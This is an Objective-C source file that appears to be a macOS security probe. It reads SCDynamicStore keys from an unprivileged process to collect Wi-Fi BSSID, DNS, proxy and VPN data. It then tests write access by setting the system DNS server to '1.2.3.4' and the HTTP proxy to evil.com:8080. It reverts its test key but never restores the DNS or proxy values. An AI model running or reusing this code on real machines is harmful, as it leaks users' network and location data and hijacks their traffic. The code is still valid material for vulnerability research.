// configd_deep.m — Deep probe of SCDynamicStore readable keys from unprivileged
// Focus: WiFi scan cache, BSSID tracking, network config, DNS, proxy
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <SystemConfiguration/SystemConfiguration.h>
#import <CoreFoundation/CoreFoundation.h>

static void print_cf_value(CFTypeRef val, int indent) {
    if (!val) { printf("(null)"); return; }
    
    CFTypeID type = CFGetTypeID(val);
    char pad[64] = {0};
    for (int i = 0; i < indent && i < 60; i++) pad[i] = ' ';
    
    if (type == CFStringGetTypeID()) {
        char buf[1024];
        CFStringGetCString(val, buf, sizeof(buf), kCFStringEncodingUTF8);
        printf("%s", buf);
    } else if (type == CFNumberGetTypeID()) {
        long long num;
        CFNumberGetValue(val, kCFNumberLongLongType, &num);
        printf("%lld", num);
    } else if (type == CFBooleanGetTypeID()) {
        printf("%s", CFBooleanGetValue(val) ? "true" : "false");
    } else if (type == CFDataGetTypeID()) {
        CFIndex len = CFDataGetLength(val);
        const UInt8 *bytes = CFDataGetBytePtr(val);
        printf("<data %ld bytes: ", (long)len);
        for (CFIndex i = 0; i < len && i < 32; i++) printf("%02x", bytes[i]);
        if (len > 32) printf("...");
        printf(">");
    } else if (type == CFDictionaryGetTypeID()) {
        CFIndex count = CFDictionaryGetCount(val);
        printf("{\n");
        CFTypeRef *keys = malloc(sizeof(CFTypeRef) * count);
        CFTypeRef *vals = malloc(sizeof(CFTypeRef) * count);
        CFDictionaryGetKeysAndValues(val, (const void**)keys, (const void**)vals);
        for (CFIndex i = 0; i < count && i < 30; i++) {
            printf("%s  ", pad);
            print_cf_value(keys[i], 0);
            printf(" = ");
            print_cf_value(vals[i], indent + 4);
            printf("\n");
        }
        if (count > 30) printf("%s  ... (%ld more)\n", pad, (long)(count - 30));
        printf("%s}", pad);
        free(keys);
        free(vals);
    } else if (type == CFArrayGetTypeID()) {
        CFIndex count = CFArrayGetCount(val);
        printf("[\n");
        for (CFIndex i = 0; i < count && i < 10; i++) {
            printf("%s  [%ld] ", pad, (long)i);
            print_cf_value(CFArrayGetValueAtIndex(val, i), indent + 4);
            printf("\n");
        }
        if (count > 10) printf("%s  ... (%ld more)\n", pad, (long)(count - 10));
        printf("%s]", pad);
    } else {
        CFStringRef desc = CFCopyDescription(val);
        char buf[256];
        CFStringGetCString(desc, buf, sizeof(buf), kCFStringEncodingUTF8);
        printf("<%s>", buf);
        CFRelease(desc);
    }
}

int main(void) {
    printf("=== SCDynamicStore Deep Probe — WiFi Info Leak Analysis ===\n\n");
    
    SCDynamicStoreRef store = SCDynamicStoreCreate(NULL, CFSTR("probe"), NULL, NULL);
    if (!store) { printf("Failed to create store\n"); return 1; }
    
    // 1. Enumerate ALL keys
    printf("--- All readable keys ---\n");
    CFArrayRef allKeys = SCDynamicStoreCopyKeyList(store, CFSTR(".*"));
    if (allKeys) {
        CFIndex count = CFArrayGetCount(allKeys);
        printf("Total keys: %ld\n\n", (long)count);
        
        // Categorize keys
        int wifi_keys = 0, network_keys = 0, dns_keys = 0, proxy_keys = 0, other_keys = 0;
        
        for (CFIndex i = 0; i < count; i++) {
            CFStringRef key = CFArrayGetValueAtIndex(allKeys, i);
            char kbuf[512];
            CFStringGetCString(key, kbuf, sizeof(kbuf), kCFStringEncodingUTF8);
            
            if (strstr(kbuf, "AirPort") || strstr(kbuf, "Wi-Fi") || strstr(kbuf, "802.11") || strstr(kbuf, "BSSID")) wifi_keys++;
            else if (strstr(kbuf, "DNS")) dns_keys++;
            else if (strstr(kbuf, "Prox")) proxy_keys++;
            else if (strstr(kbuf, "IPv") || strstr(kbuf, "Interface") || strstr(kbuf, "Network")) network_keys++;
            else other_keys++;
        }
        
        printf("Categories: WiFi=%d, Network=%d, DNS=%d, Proxy=%d, Other=%d\n\n", 
               wifi_keys, network_keys, dns_keys, proxy_keys, other_keys);
        
        // Print security-interesting keys with values
        printf("--- Security-relevant key values ---\n\n");
        
        const char *interesting_patterns[] = {
            "AirPort", "Wi-Fi", "BSSID", "SSID", "802.11",
            "IPv4", "IPv6", "DNS", "Router", "Gateway",
            "Proxy", "Interface/en", "Global", "VPN",
            "Setup:/Network/Service",
            NULL
        };
        
        for (CFIndex i = 0; i < count; i++) {
            CFStringRef key = CFArrayGetValueAtIndex(allKeys, i);
            char kbuf[512];
            CFStringGetCString(key, kbuf, sizeof(kbuf), kCFStringEncodingUTF8);
            
            int interesting = 0;
            for (int p = 0; interesting_patterns[p]; p++) {
                if (strstr(kbuf, interesting_patterns[p])) { interesting = 1; break; }
            }
            
            if (interesting) {
                printf("[%s]\n", kbuf);
                CFPropertyListRef val = SCDynamicStoreCopyValue(store, key);
                if (val) {
                    printf("  ");
                    print_cf_value(val, 2);
                    printf("\n\n");
                    CFRelease(val);
                } else {
                    printf("  (no value)\n\n");
                }
            }
        }
        
        CFRelease(allKeys);
    }
    
    // 2. Test SCDynamicStoreSetValue — can we modify config?
    printf("\n--- Write test (SCDynamicStoreSetValue) ---\n");
    {
        CFStringRef testKey = CFSTR("State:/Network/TestInjection");
        CFStringRef testVal = CFSTR("injected_by_probe");
        Boolean set = SCDynamicStoreSetValue(store, testKey, testVal);
        printf("  Set test key: %s\n", set ? "SUCCESS" : "FAILED");
        if (set) {
            // Read it back
            CFPropertyListRef readback = SCDynamicStoreCopyValue(store, testKey);
            if (readback) {
                printf("  Read back: ");
                print_cf_value(readback, 4);
                printf("\n");
                CFRelease(readback);
            }
            // Clean up
            SCDynamicStoreRemoveValue(store, testKey);
        }
        
        // Try to modify DNS
        CFStringRef dnsKey = CFSTR("State:/Network/Global/DNS");
        CFMutableDictionaryRef fakeDNS = CFDictionaryCreateMutable(NULL, 0,
            &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
        CFStringRef maliciousServer = CFSTR("1.2.3.4");
        CFArrayRef servers = CFArrayCreate(NULL, (const void**)&maliciousServer, 1, &kCFTypeArrayCallBacks);
        CFDictionarySetValue(fakeDNS, CFSTR("ServerAddresses"), servers);
        
        Boolean dnsSet = SCDynamicStoreSetValue(store, dnsKey, fakeDNS);
        printf("  Modify DNS: %s\n", dnsSet ? "** SUCCESS — DNS HIJACK POSSIBLE **" : "DENIED (expected)");
        
        CFRelease(servers);
        CFRelease(fakeDNS);
        
        // Try to modify proxy settings
        CFStringRef proxyKey = CFSTR("State:/Network/Global/Proxies");
        CFMutableDictionaryRef fakeProxy = CFDictionaryCreateMutable(NULL, 0,
            &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
        CFDictionarySetValue(fakeProxy, CFSTR("HTTPEnable"), kCFBooleanTrue);
        CFDictionarySetValue(fakeProxy, CFSTR("HTTPProxy"), CFSTR("evil.com"));
        CFNumberRef port = NULL;
        int p = 8080;
        port = CFNumberCreate(NULL, kCFNumberIntType, &p);
        CFDictionarySetValue(fakeProxy, CFSTR("HTTPPort"), port);
        
        Boolean proxySet = SCDynamicStoreSetValue(store, proxyKey, fakeProxy);
        printf("  Modify Proxy: %s\n", proxySet ? "** SUCCESS — PROXY HIJACK POSSIBLE **" : "DENIED (expected)");
        
        CFRelease(port);
        CFRelease(fakeProxy);
    }
    
    CFRelease(store);
    return 0;
}
